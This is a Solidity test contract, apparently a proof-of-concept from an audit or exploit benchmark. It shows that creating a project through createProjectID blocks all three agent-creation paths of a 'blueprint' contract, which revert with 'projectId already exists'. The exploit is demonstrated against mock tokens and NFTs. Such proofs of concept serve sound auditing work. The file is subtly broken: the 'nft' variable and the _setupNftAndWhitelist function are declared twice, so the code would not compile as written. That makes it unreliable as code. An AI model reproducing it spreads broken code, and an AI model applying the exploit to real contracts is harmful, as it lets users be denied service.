// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_110_L09_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xA77AC);
    address internal constant VICTIM = address(0xB0B);
    MockERC721 internal nft;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(VICTIM, 1000e18);
        mockToken.mint(ATTACKER, 1000e18);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _setupNftAndWhitelist() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(ATTACKER, 1);
        blueprint.addWhitelistAddress(ATTACKER);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupPayment();
        _setupNftAndWhitelist();

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Probe 1: legitimate agent creation on a fresh projectId succeeds.
        bytes32 projectIdV = keccak256("victim-project");
        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            projectIdV,
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );
        vm.prank(VICTIM);
        bool okBefore = _probe("agentCreationAfterCreateProjectID", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attacker creates a project via the standalone createProjectID path.
        vm.prank(ATTACKER);
        bytes32 projectIdP = blueprint.createProjectID();

        // Probe 2: attacker tries to create an agent on the project they just created.
        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            projectIdP,
            "base64Proposal2",
            address(0),
            "serverURL",
            address(mockToken)
        );
        vm.prank(ATTACKER);
        bool okAfter = _probe("agentCreationAfterCreateProjectID", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should revert");

        // Blast radius: NFT and whitelist agent creation paths also revert.
        vm.prank(ATTACKER);
        vm.expectRevert("projectId already exists");
        blueprint.createAgentWithNFT(projectIdP, "base64Proposal3", address(0), "serverURL", 1);

        vm.prank(ATTACKER);
        vm.expectRevert("projectId already exists");
        blueprint.createAgentWithWhitelistUsers(projectIdP, "base64Proposal4", address(0), "serverURL", 1);
    }

    MockERC721 internal nft;

    function _setupNftAndWhitelist() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(ATTACKER, 1);
        blueprint.addWhitelistAddress(ATTACKER);
    }
}
